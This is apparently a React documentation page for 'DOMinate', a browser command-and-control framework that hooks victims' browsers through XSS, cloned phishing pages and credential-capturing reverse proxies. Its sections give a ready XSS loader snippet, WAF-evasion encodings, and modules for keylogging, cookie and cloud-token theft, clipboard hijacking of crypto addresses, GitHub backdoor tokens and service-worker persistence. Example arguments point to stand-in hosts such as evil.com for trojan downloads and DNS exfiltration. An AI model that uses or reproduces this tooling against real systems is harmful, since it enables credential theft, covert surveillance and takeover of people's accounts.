import React, { useState } from 'react';

const SECTIONS = [
  {
    id: 'what-is',
    title: 'What is DOMinate',
    content: `**DOMinate** is a browser C2 framework. It injects a JS hook into the victim's browser via XSS or phishing, opens a WebSocket session to the server, and lets you run modules remotely to steal data, do recon, manipulate pages, pivot through internal networks, etc.

**Architecture:**
- **Hook** - JS agent running in the victim's browser, connects via WSS to C2, receives and executes modules
- **Hooklet** - compiled bundle (hook + selected modules), served as .js by the server
- **Server** - FastAPI + WebSocket, manages sessions, receives results, stores loot
- **Panel** - React operator interface (this screen)
- **Modules** - JS scripts that execute actions in the browser (recon, creds, spy, etc.)
- **Loot** - central data store for captured data (cookies, keystrokes, tokens, screenshots...)
- **Builder** - delivery vector generator (phishing pages, XSS payloads, QR codes, etc.)`,
  },
  {
    id: 'flow',
    title: 'Attack Flow',
    content: `**Path A — Compiled Hooklet (XSS / Delivery):**
1. **Hooklets** → + New Hooklet → select modules → Create → Build
2. **Builder** → select hooklet → choose delivery (phishing, XSS, QR, etc.) → Generate
3. Victim accesses the page/payload → hook loads in browser
4. **Sessions** shows active session (IP, user-agent, URL)
5. **Session Detail** → run modules, JS Console, monitor results
6. **Loot** → export JSON/CSV

**Path B — Proxy Hooklet (MITM):**
1. **Listeners** → **Templates** tab → pick a template (GitHub, O365, Okta, etc.)
2. Click **Import & Create** → go to **Deployments** tab → **Deploy**
3. Proxy starts on a port (e.g. :9000), proxying the real target site
4. Victim accesses the proxy → sees the real site, but hook.js is injected
5. Credentials and tokens are captured automatically → go to **Loot**
6. Hooked session appears in **Sessions** → you can operate modules normally

**When to use each:**
- **Compiled** = you have XSS, want delivery via phishing/social engineering, or want payload embedded in SVG/HTML
- **Proxy** = you want to capture login credentials transparently, like evilginx. Easier, zero XSS needed`,
  },
  {
    id: 'hooklets',
    title: 'Hooklets',
    content: `**What it is:** compiled JS bundle = hook (C2 agent) + selected modules. This is the file the victim will load.

**Creating a hooklet:**
1. **Hooklets** → **+ New Hooklet** → opens modal
2. **Name** - identifier (e.g. "CredHarvester", "PassiveRecon")
3. **Description** - optional, to remember the purpose
4. **Modules** - checkboxes grouped by category. Check the ones you want embedded in the payload
5. **Obfuscation Level:**
   - **1 (Minify)** - only removes whitespace and line breaks, smaller and faster payload
   - **2 (Variable Morph)** - minifies + renames variables to random names, harder to read
   - **3 (Full)** - minifies + renames + string shuffling + control flow flattening, maximum evasion
6. **Persistence** - mechanisms to keep the hook alive after reload:
   - **ServiceWorker** - intercepts navigations and re-injects hook in every loaded page
   - **Cache Poison** - injects hook into cached responses via Cache Storage API
   - **Push Notifications** - reactivates hook via Web Push when browser receives notification
   - **Storage Layer** - uses IndexedDB/localStorage to persist config and offline loot queue
7. **Alt Comms** - alternative communication channel (default is WebSocket):
   - **XHR Long Polling** - fallback when WebSocket is blocked by proxy/WAF
   - **SSE** - Server-Sent Events stream + POST, passes through proxies that block WS
   - **DNS Exfil** - exfiltrates data via DNS queries, bypasses CSP completely (send only)
   - **WebRTC** - P2P data channel, bypasses corporate proxy
8. **Create Hooklet** → saves as draft
9. On the card, click **Build** → compiles the final JS

**Card actions:**
- **Edit** - reopens modal to change config
- **Build / Rebuild** - compiles (or recompiles) payload
- **Copy URL** - copies delivery URL (appears only after build)
- **Delete** - deletes hooklet

**Payload URL (after build):**
\`\`\`
https://<server>:8443/api/v1/hooklets/<id>/payload
\`\`\`

**Manual injection (without Builder):**
- Script tag: \`<script src="URL"></script>\`
- Safe stored XSS: \`<script>if(!window.__dom_h){window.__dom_h=1;var s=document.createElement('script');s.src='URL';document.head.appendChild(s)}</script>\`
- The guard \`if(!window.__dom_h)\` prevents re-execution when the DOM re-renders (SPA, chat, etc.)`,
  },
  {
    id: 'builder',
    title: 'Builder (Delivery)',
    content: `**What it is:** generates ready-made delivery vectors that load the hooklet in the victim's browser. You don't need to write the payload by hand.

**How to use:**
1. **Builder** in the menu → select the **hooklet** from dropdown (Hook URL auto-fills)
2. Choose the **type** in tabs → configure → **Generate Payload**
3. Copy or download the result

**Delivery types:**

**Phishing** - clones a real login page and injects the hook. The victim sees an identical page, but the hook is running.
- \`Target URL to Clone\` - URL of the page to clone (e.g. O365 login)

**HTML Smuggling** - generates an HTML file that, when opened, assembles and downloads a payload via pure JS. Bypasses email filters and proxies that scan attachments.
- \`Decoy Template\` - file appearance: Invoice, Document, Security Alert
- \`Filename\` - generated file name

**XSS Payload** - generates ready-made XSS strings for injection into vulnerable fields. Each variant is a different technique.
- \`Variant\` - payload type: Script tag, IMG tag, SVG, Event Handler, IFrame, Meta Redirect, or All (generates all)
- \`Encoding Chain\` - applies encodings in sequence to evade WAF: base64, url, html_entity, unicode, hex, double_url, jsfuck
- \`Context\` - where you're injecting: None (raw), HTML Attribute, Inside Script, Template Literal. Adjusts payload for the injection context

**SVG** - generates SVG file with embedded JS. Useful when the app accepts SVG uploads (avatars, etc.) and the browser renders it.
- \`Template\` - appearance: Chart, Diagram, Icon

**Redirect Chain** - generates a chain of redirects across N domains before landing on the hook. Hinders tracking.
- \`Number of Hops\` - how many redirects (1-10)
- \`Redirect Domains\` - intermediate URLs (one per line)

**QR Code** - generates QR code pointing to a landing page with hook. For physical attacks (posters, printed emails, etc.).
- \`Landing Template\` - page type: WiFi Connect, Event Check-in, Payment Confirmation
- \`Logo URL\` - custom logo in QR center (optional)

**Watering Hole** - generates JS script to inject into sites you've already compromised. The script loads the hook for every visitor.
- \`Variant\` - injection technique: Script Tag, DOM Manipulation, XHR Intercept, or All

**Browser-in-Browser (BitB)** - generates a fake login window (popup simulated in CSS/JS) that looks like Google/Microsoft/Apple. Captures credentials without leaving the page.
- \`Login Template\` - visual: Google, Microsoft, Apple, Generic
- \`Target URL\` - URL shown in the fake popup address bar`,
  },
  {
    id: 'listeners',
    title: 'Listeners (Proxy Hooklets)',
    content: `**What it is:** reverse proxy that MITMs the target site. The victim accesses your domain thinking it's the real site. The proxy forwards everything to the real site, but auto-injects hook.js and captures credentials and tokens in real time. Works like evilginx/modlishka integrated into DOMinate.

**Two types of hooklet:**
- **Compiled** (default) - static JS bundle, must be delivered via XSS/phishing/delivery builder. Created in the Hooklets screen
- **Proxy** - reverse proxy that listens on a separate port (9000+), auto-injects hook in every HTML response and sniffs forms/tokens. Created via Templates in Listeners

**How to use:**
1. **Listeners** → **Templates** tab → pick a template (GitHub, Microsoft 365, Okta, etc.)
2. Click **Import & Create** - imports the config and creates the proxy hooklet
3. Go to **Deployments** tab → click **Deploy** on the card
4. Proxy starts on the indicated port (e.g. :9000)
5. Victim accesses the proxy (e.g. http://your-ip:9000/login) - sees the real site proxied
6. When they log in, creds and tokens go to **Loot** automatically

**What the proxy does:**
- Proxies all target site traffic transparently
- Strips security headers (CSP, HSTS, X-Frame-Options)
- Injects hook.js into every HTML response
- Captures credentials via POST form sniffer (fields configured in the template)
- Captures session tokens/cookies from responses
- Injected hook runs auto modules (fingerprint, cookie_steal, form_grabber, etc.)

**Available templates:** GitHub, Microsoft 365, Google Workspace, Okta, AWS Console, Slack, Jira, Citrix, Generic Login

**In a real pentest:**
1. VPS with public IP + lookalike domain (e.g. github-security-review.com)
2. DNS pointing to VPS
3. Proxy on port 443 with SSL (template has ssl: auto)
4. Send link to target → creds + session token captured

**Stats:** running, proxy hooklets, creds captured, tokens captured
**Card shows:** status, port, target domains, modules, hooked sessions, creds/tokens captured
**Actions:** Deploy (starts proxy), Stop (kills proxy)`,
  },
  {
    id: 'sessions',
    title: 'Sessions',
    content: `**What it is:** each session = a hooked browser. The hook connected via WebSocket and is responding to commands.

**Status:**
- **Active** (green) - connected, responding
- **Inactive** (yellow) - hasn't responded in the last heartbeats
- **Dead** (red) - connection lost

**List (Sessions in the menu):**
- Table: status, IP, user-agent, vector (xss/phishing/mitm/injection), first/last seen
- Filters: all, active, inactive, dead
- Checkbox → select multiple → "Remove selected"
- Export JSON/CSV

**Session dies when:** tab closed, navigation without persistence, reload without hook, cache cleared.

**Session Detail (click on session):**

**Run Module** - dropdown with all available modules. Select → JSON args pre-fill with example → edit if needed → **Run**. Result appears in Task History.

**JS Console** - interactive terminal. Type JS, executes in the victim's browser, result comes back. Useful for: \`document.cookie\`, \`localStorage.getItem('token')\`, \`navigator.userAgent\`, any JS.

**Task History** - list of executed modules. Status: pending → sent → running → completed/failed. Click to expand JSON result. **Stop** button to kill persistent tasks (keylogger, etc.).

**Loot** - captured items from this specific session.

**Kill Session** - red button, terminates the session (asks for confirmation).`,
  },
  {
    id: 'modules-recon',
    title: 'Modules: recon',
    content: `Reconnaissance modules - collect browser and page information without altering anything.

**fingerprint** - generates unique browser fingerprint: canvas hash, WebGL renderer, audio context, plugins, fonts, screen size, timezone, user-agent. Identifies the browser even without cookies.
- args: none

**dom_dump** - full page dump: entire HTML, forms, links, loaded scripts, meta tags, iframes. Returns ~17KB of page data.
- args: \`{"include_html": true, "include_storage": true, "include_forms": true}\`

**storage_dump** - extracts all browser storage: cookies, localStorage, sessionStorage, IndexedDB databases, Cache Storage entries. Grabs auth tokens, preferences, sensitive data.
- args: none

**resource_enum** - lists all loaded resources (JS, CSS, images, fonts, XHR) via Performance API with timing for each. Reveals internal APIs, CDNs, third-party scripts.
- args: \`{"type": "script"}\` (filter by type, optional)

**port_scan** - browser-based port scanner using fetch + image probes. Detects services on the internal network from the victim's browser.
- args: \`{"target": "192.168.1.1", "ports": [22, 80, 443, 8080], "timeout": 3000}\`
- targets accepts array: \`{"targets": ["10.0.0.1", "10.0.0.2"]}\`

**app_enum** - detects installed applications on the victim's machine via protocol handler probing (e.g. slack://, steam://, vscode://). May trigger browser popups.
- args: \`{"timeout": 2000}\`

**network_map** - discovers local network IPs via WebRTC ICE candidates. Reveals victim's internal IP and gateways without any visible network request.
- args: \`{"timeout": 5000}\``,
  },
  {
    id: 'modules-creds',
    title: 'Modules: creds',
    content: `Credential theft modules - capture cookies, passwords, tokens, everything the user types or stores.

**cookie_steal** - extracts all accessible cookies via document.cookie + auth tokens from localStorage/sessionStorage. Returns name, value, flags for each cookie.
- args: none
- result goes to Loot automatically

**autofill_grab** - creates invisible form fields on the page so the browser auto-fills with saved data (name, email, address, card). Passive autofill harvesting.
- args: \`{"waitTime": 3000}\` (time in ms to wait for autofill)

**form_grabber** *(persistent)* - intercepts ALL form submissions + fetch/XHR requests. Captures fields, passwords, CSRF tokens. Runs continuously until stopped.
- args: none
- data goes to Loot in real time

**keylogger** *(persistent)* - captures all keystrokes with context of which field/page. Detects form submissions and clipboard pastes. Flushes periodically to Loot.
- args: \`{"interval": 5000, "maxBuffer": 500}\`
- interval = sends batch every N ms | maxBuffer = sends when N keystrokes reached

**clipboard_monitor** *(persistent)* - monitors all copy, cut and paste events. Captures copied content (passwords, tokens, sensitive data). Runs continuously.
- args: \`{"interval": 1000, "duration": 30000}\`
- duration = auto-stops after N ms (0 = infinite)`,
  },
  {
    id: 'modules-spy',
    title: 'Modules: spy',
    content: `Surveillance modules - monitor activity, capture screen, intercept requests.

**screenshot** - captures full page screenshot via DOM cloning + SVG foreignObject → canvas → PNG/JPEG. Single capture.
- args: \`{"format": "png", "quality": 0.8}\`

**screencast** *(persistent)* - periodic screenshots. Generates a sequence of captures to follow what the victim does over time.
- args: \`{"interval": 3000, "quality": 0.6}\`
- interval = captures every N ms

**tab_monitor** - monitors tab state: visibility (active/minimized), focus, current URL, title. Detects when the user leaves and returns to the tab.
- args: none

**dom_watcher** *(persistent)* - observes DOM mutations via MutationObserver. Detects added/removed elements, changed attributes. Useful for seeing dynamically loaded content.
- args: \`{"selector": "body", "attributes": true, "childList": true, "batchInterval": 500}\`

**input_mirror** *(persistent)* - mirrors all user interaction: keys, clicks, focus, blur, form interactions. More granular than keylogger - captures full context.
- args: \`{"batchInterval": 1000, "captureKeys": true}\`

**request_intercept** - intercepts and logs ALL fetch and XHR requests made by the page, including headers and body. Reveals internal APIs, tokens in headers, sensitive data in transit.
- args: \`{"captureBody": true, "captureResponse": true, "maxBodySize": 10240}\``,
  },
  {
    id: 'modules-manipulate',
    title: 'Modules: manipulate',
    content: `Manipulation modules - alter the page seen by the victim. Visible if misused.

**phish_inject** - injects fake login overlay on the page (branded templates: Microsoft, Google, etc.). When the victim types credentials, captures and sends to C2.
- args: \`{"template": "microsoft", "redirect_url": ""}\`
- \`redirectUrl\` + \`mode\`: **"newtab"** (default, opens in new tab, session survives) or **"redirect"** (navigates in same tab - **KILLS the session**, hook dies)

**content_swap** - swaps visible page content by rules. Can replace text, inject HTML into elements, change attributes.
- args: \`{"replacements": [{"old_text": "Balance: $5,000", "new_text": "Balance: $0.00"}, {"selector": "#status", "content": "<b>Blocked</b>"}]}\`

**download_drop** - forces file download in the victim's browser. Downloads from a remote URL or base64 data.
- args: \`{"url": "https://evil.com/trojan.exe", "filename": "update.exe"}\` or \`{"data": "SGVsbG8=", "filename": "doc.txt", "mime": "text/plain"}\`
- **REQUIRED** to pass \`url\` or \`data\` - without args the module refuses to execute (accidental fire protection)

**clipboard_hijack** - replaces clipboard content when the victim copies text matching patterns. E.g. swaps copied Bitcoin address with yours.
- args: \`{"crypto_addresses": {"btc": "1YourAddressHere", "eth": "0xYourAddressHere"}}\``,
  },
  {
    id: 'modules-network',
    title: 'Modules: network',
    content: `Network modules - use the victim's browser to pivot and scan the internal network.

**intranet_spider** - spider/crawler that navigates internal pages from the victim's browser. Extracts links, forms, metadata from each page found. Discovers internal applications.
- args: \`{"start_url": "http://intranet.local", "depth": 2, "maxPages": 50}\`
- without start_url: uses the current URL as starting point

**websocket_scan** - tests WebSocket connections on multiple endpoints. Detects WebSocket services running on the internal network.
- args: \`{"targets": ["localhost:8080", "10.0.0.1:3000"], "timeout": 5000, "concurrency": 5}\`

**http_proxy** - turns the hooked browser into an HTTP proxy. C2 sends requests, browser executes them and returns responses. Allows accessing the internal network through the victim's browser.
- args: \`{"pollInterval": 3000}\`
- pollInterval = how often the browser checks for pending requests at the C2`,
  },
  {
    id: 'modules-exfil',
    title: 'Modules: exfil',
    content: `Exfiltration modules - alternative channels to extract data without relying on the main WebSocket.

**beacon** - exfiltrates data via \`navigator.sendBeacon()\`. Works even during page unload (when the victim closes the tab). Data goes as POST.
- args: \`{"url": "/collect/beacon", "data": "data_here"}\`
- without args: exfiltrates document.cookie by default

**dns_prefetch** - encodes data in subdomains and triggers DNS prefetch via link tags. Data leaves as DNS queries, completely bypassing CSP and content filters.
- args: \`{"data": "secret_data", "domain": "exfil.evil.com", "delay": 50}\`
- data is fragmented into DNS labels of up to 63 chars

**steganography** - hides data in image pixels using LSB (Least Significant Bit). Generates a PNG image that visually looks normal but contains hidden data.
- args: \`{"data": "secret_message", "bits": 1}\`
- bits = how many bits per color channel to use (1 = most discrete, 2+ = more capacity)

**css_leak** - leaks field values character-by-character via CSS. Creates CSS rules that make background requests for each character of the input value. Works without JS.
- args: \`{"selector": "input[type=password]", "callback_url": "/collect/css"}\`

**webrtc_channel** - opens a WebRTC peer-to-peer data channel for exfiltration. Bypasses corporate proxies because traffic is direct P2P.
- args: \`{"data": "exfil_payload", "stun_server": "stun:stun.l.google.com:19302"}\`
- supports TURN server: \`{"turn_server": "turn:relay.com", "turn_user": "u", "turn_pass": "p"}\``,
  },
  {
    id: 'modules-cloud',
    title: 'Modules: cloud',
    content: `Cloud modules - extract tokens and data from authenticated sessions in cloud/SaaS services.

**aws_session** - searches for AWS credentials in the browser: access keys (AKIA*/ASIA*), secret keys, session tokens in cookies, localStorage, inline scripts, meta tags.
- args: none
- works if the victim is logged into AWS Console

**azure_session** - extracts Azure AD tokens and MSAL cache from the browser. Captures access tokens, refresh tokens, ID tokens from authenticated Microsoft sessions.
- args: none
- works if the victim is logged into Azure Portal / O365

**gcp_session** - extracts OAuth tokens and GCP project info. Captures tokens from cookies and storage, identifies associated projects.
- args: none
- works if the victim is logged into Google Cloud Console

**slack_dump** - uses the victim's Slack session token to dump: workspace info, user list, channels, message history.
- args: \`{"messageLimit": 100}\`
- works if the victim has Slack open in the browser

**github_backdoor** - creates Personal Access Tokens (PATs) or deploy keys on the victim's GitHub account using the authenticated session. **Destructive** - creates artifacts on the account.
- args: configurable

**o365_mail** - reads Office 365 emails via Graph API, extracting the session token from the browser.
- args: \`{"count": 50}\` (number of emails to read)`,
  },
  {
    id: 'modules-persist',
    title: 'Modules: persist',
    content: `Persistence modules - keep the hook alive even after reload/navigation. Leave artifacts in the browser.

**sw_install** - installs a Service Worker that intercepts all HTML responses and injects the hook. Any page the victim opens on the same origin will automatically load the hook.
- args: \`{"hook_url": "HOOKLET_URL", "scope": "/"}\`
- **warning:** Service Workers persist until manually removed in about:serviceworkers

**cache_poison** - injects the hook into already-cached HTML and JS responses via Cache Storage API. When the page loads from cache, it comes with the hook embedded.
- args: \`{"hook_url": "HOOKLET_URL"}\`

**push_subscribe** - registers a Web Push subscription and configures it to reactivate the hook when a push notification arrives. Works even with browser closed (if the OS delivers the notification).
- args: \`{"app_server_key": "VAPID_KEY", "hook_url": "HOOKLET_URL", "scope": "/"}\``,
  },
  {
    id: 'modules-spread',
    title: 'Modules: spread + loot',
    content: `**Spread modules** - spread the hook to other contexts.

**link_poison** - rewrites all page links to redirect through the hook landing page. When the victim clicks any link, it passes through the hook first.
- args: \`{"redirect_url": "/hook-landing", "selector": "a[href]", "exclude": ["logout"]}\`

**shared_worker** - creates SharedWorker that injects hook in all tabs of the same origin. If the victim opens another tab of the same site, the hook loads there too.
- args: \`{"hook_url": "HOOKLET_URL"}\`

---

**Loot** - central captured data store.

**How data arrives:** creds/*, spy/*, recon/* modules copy results automatically. Persistent modules (keylogger, form_grabber, clipboard_monitor, dom_watcher, input_mirror) send in real time.

**Categories:** credential, cookies, tokens, forms, keystrokes, recon, screenshots, dom, network, uncategorized.

**Features:** filter by category, click to expand JSON, keystrokes rendered as readable text, export JSON/CSV, pagination of 50.`,
  },
  {
    id: 'network-page',
    title: 'Network',
    content: `**What it is:** network map built automatically from recon/network module results.

**How to populate:** run port_scan, network_map or intranet_spider on a session. Results go to Loot with category "network" and the Network page reads and builds the visualization.

**What it shows:**
- Stats: hosts, unique ports, services
- Table: IP, open ports, services, session that discovered them
- Visual grid: card per host
- Filters: by session, port, service`,
  },
  {
    id: 'settings-dash',
    title: 'Settings + Dashboard',
    content: `**Dashboard** - home screen with overview: total sessions, active sessions, loot items, recent sessions, live event feed, latest loot items.

**Settings** - C2 and operator info (read-only):
- C2 Config: host, port, protocol, modules path
- Operator: username, role, last login
- Stats: total sessions, active, loot, hooklets
- To change server config: edit the configuration file and restart`,
  },
  {
    id: 'custom-modules',
    title: 'Custom Modules',
    content: `**Create custom module:** Modules → **+ New Module**

**Fields:**
- **Category** - category (e.g. "custom", or use existing like "recon")
- **Name** - identifier (a-z, 0-9, _, -)
- **Description** - what it does
- **Code** - JS code following the template

**Template:**
\`\`\`
(async function(args, report) {
  // args = JSON passed in Run Module
  // report = runner API

  // ONE-SHOT: returns result
  return { data: document.title };

  // PERSISTENT: calls report.loot() and returns stop
  report.loot({ type: "my_data", value: "..." });
  return {
    persistent: true,
    stop: function() { /* cleanup: remove listeners, timers */ }
  };
})
\`\`\`

**API available in the module:**
- \`report(data)\` or \`report.report(data)\` - sends result (overwrites Task result)
- \`report.loot(data)\` - sends to Loot (incremental, doesn't overwrite)
- \`report.query(selector)\` - document.querySelector
- \`report.queryAll(selector)\` - document.querySelectorAll → array
- \`report.createElement(tag)\` - document.createElement
- \`report.listen(target, event, handler)\` - addEventListener with auto-cleanup
- \`report.setInterval(fn, ms)\` - setInterval with auto-cleanup
- \`report.setTimeout(fn, ms)\` - setTimeout with auto-cleanup
- \`report.onCleanup(fn)\` - registers cleanup function
- \`report.stop()\` - stops the module

**One-shot vs Persistent:**
- One-shot: executes, returns result, ends. E.g.: fingerprint, cookie_steal
- Persistent: runs continuously, sends data via report.loot(), returns \`{persistent: true, stop: fn}\`. E.g.: keylogger, form_grabber`,
  },
  {
    id: 'tips',
    title: 'Tips',
    content: `**Stealth:** start with fingerprint + storage_dump + cookie_steal (zero page alteration). Then keylogger + form_grabber (invisible but persistent). Only use manipulate if necessary.

**Don't kill the session:** phish_inject mode should be "newtab" (default). "redirect" navigates and kills the hook. download_drop requires args - without them, it won't fire.

**Persistence with caution:** sw_install and cache_poison work but leave artifacts the user can see in about:serviceworkers or DevTools.

**Persistent modules:** keylogger, form_grabber, clipboard_monitor, dom_watcher, input_mirror run until Stop or session dies. Data goes to Loot incrementally.

**XSS delivery:** use \`<script>\` with once-guard \`if(!window.__dom_h)\`, not \`<img onerror>\` (re-fires on every render).

**Cloud modules:** only work if the victim is logged into the service (AWS Console, Azure Portal, Slack, etc.).

**Export:** always export Loot as JSON/CSV before closing the engagement.

**Custom modules:** if you need something that doesn't exist, create it in Modules → + New Module.`,
  },
];

export default function Docs() {
  const [active, setActive] = useState('what-is');

  return (
    <div className="flex h-full">
      <nav className="w-48 shrink-0 border-r border-gray-800 py-4 px-3 space-y-0.5 overflow-y-auto">
        <div className="text-xs uppercase tracking-wider text-gray-500 font-semibold px-2 mb-3">
          Docs
        </div>
        {SECTIONS.map((s) => (
          <button
            key={s.id}
            onClick={() => setActive(s.id)}
            className={`block w-full text-left px-2 py-1.5 rounded text-xs transition-colors ${
              active === s.id
                ? 'bg-gray-800 text-red-400 font-medium'
                : 'text-gray-400 hover:text-gray-200 hover:bg-gray-800/50'
            }`}
          >
            {s.title}
          </button>
        ))}
      </nav>

      <div className="flex-1 overflow-y-auto p-6">
        {SECTIONS.filter((s) => s.id === active).map((s) => (
          <div key={s.id}>
            <h2 className="text-xl font-semibold text-gray-100 mb-4">{s.title}</h2>
            <div className="prose prose-invert prose-sm max-w-none">
              <MarkdownLite text={s.content} />
            </div>
          </div>
        ))}
      </div>
    </div>
  );
}

function MarkdownLite({ text }) {
  const lines = text.split('\n');
  const elements = [];
  let i = 0;

  function getIndent(ln) {
    const m = ln.match(/^(\s*)/);
    return m ? m[1].length : 0;
  }

  function isBullet(ln) {
    return ln.trimStart().startsWith('- ');
  }

  function isNumbered(ln) {
    return /^\d+\.\s/.test(ln.trimStart());
  }

  function parseBulletList(indent) {
    const items = [];
    while (i < lines.length && isBullet(lines[i]) && getIndent(lines[i]) === indent) {
      const content = lines[i].trimStart().slice(2);
      i++;
      let subList = null;
      if (i < lines.length && isBullet(lines[i]) && getIndent(lines[i]) > indent) {
        subList = parseBulletList(getIndent(lines[i]));
      }
      items.push({ content, subList });
    }
    return (
      <ul className="list-disc space-y-1 text-gray-300 text-sm pl-5">
        {items.map((item, j) => (
          <li key={j}>
            <InlineFormat text={item.content} />
            {item.subList}
          </li>
        ))}
      </ul>
    );
  }

  function parseNumberedList() {
    const items = [];
    while (i < lines.length && isNumbered(lines[i]) && getIndent(lines[i]) === 0) {
      const content = lines[i].replace(/^\d+\.\s/, '');
      i++;
      let subList = null;
      if (i < lines.length && isBullet(lines[i]) && getIndent(lines[i]) > 0) {
        subList = parseBulletList(getIndent(lines[i]));
      }
      items.push({ content, subList });
    }
    return (
      <ol className="list-decimal space-y-1.5 my-2 text-gray-300 text-sm pl-5">
        {items.map((item, j) => (
          <li key={j}>
            <InlineFormat text={item.content} />
            {item.subList}
          </li>
        ))}
      </ol>
    );
  }

  while (i < lines.length) {
    const line = lines[i];

    if (line.startsWith('```')) {
      const codeLines = [];
      i++;
      while (i < lines.length && !lines[i].startsWith('```')) {
        codeLines.push(lines[i]);
        i++;
      }
      i++;
      elements.push(
        <pre key={elements.length} className="bg-neutral-950 border border-gray-800 rounded-md px-4 py-3 my-3 overflow-x-auto">
          <code className="text-xs text-gray-300 font-mono">{codeLines.join('\n')}</code>
        </pre>
      );
      continue;
    }

    if (line.startsWith('|') && lines[i + 1]?.match(/^\|[\s-|]+$/)) {
      const headerCells = line.split('|').filter(Boolean).map((c) => c.trim());
      i += 2;
      const rows = [];
      while (i < lines.length && lines[i].startsWith('|')) {
        rows.push(lines[i].split('|').filter(Boolean).map((c) => c.trim()));
        i++;
      }
      elements.push(
        <div key={elements.length} className="my-3 overflow-x-auto">
          <table className="w-full text-sm border border-gray-800 rounded">
            <thead>
              <tr className="border-b border-gray-800 bg-gray-900/50">
                {headerCells.map((h, j) => (
                  <th key={j} className="text-left px-3 py-2 text-gray-400 text-xs font-semibold">
                    <InlineFormat text={h} />
                  </th>
                ))}
              </tr>
            </thead>
            <tbody className="divide-y divide-gray-800/50">
              {rows.map((row, ri) => (
                <tr key={ri}>
                  {row.map((cell, ci) => (
                    <td key={ci} className="px-3 py-1.5 text-gray-300 text-xs">
                      <InlineFormat text={cell} />
                    </td>
                  ))}
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      );
      continue;
    }

    if (line.trim() === '') {
      elements.push(<div key={elements.length} className="h-2" />);
      i++;
      continue;
    }

    if (line.trim() === '---') {
      elements.push(<hr key={elements.length} className="border-gray-800 my-4" />);
      i++;
      continue;
    }

    if (isNumbered(line) && getIndent(line) === 0) {
      elements.push(
        <React.Fragment key={elements.length}>{parseNumberedList()}</React.Fragment>
      );
      continue;
    }

    if (isBullet(line)) {
      elements.push(
        <div key={elements.length} className="my-2">
          {parseBulletList(getIndent(line))}
        </div>
      );
      continue;
    }

    elements.push(
      <p key={elements.length} className="text-gray-300 text-sm leading-relaxed my-1">
        <InlineFormat text={line} />
      </p>
    );
    i++;
  }

  return <>{elements}</>;
}

function InlineFormat({ text }) {
  const parts = [];
  const regex = /(\*\*(.+?)\*\*|`(.+?)`)/g;
  let last = 0;
  let match;

  while ((match = regex.exec(text)) !== null) {
    if (match.index > last) {
      parts.push(<span key={parts.length}>{text.slice(last, match.index)}</span>);
    }
    if (match[2]) {
      parts.push(<strong key={parts.length} className="text-gray-100 font-semibold">{match[2]}</strong>);
    } else if (match[3]) {
      parts.push(
        <code key={parts.length} className="bg-gray-800 text-red-400 px-1 py-0.5 rounded text-xs font-mono">
          {match[3]}
        </code>
      );
    }
    last = match.index + match[0].length;
  }

  if (last < text.length) {
    parts.push(<span key={parts.length}>{text.slice(last)}</span>);
  }

  return <>{parts}</>;
}
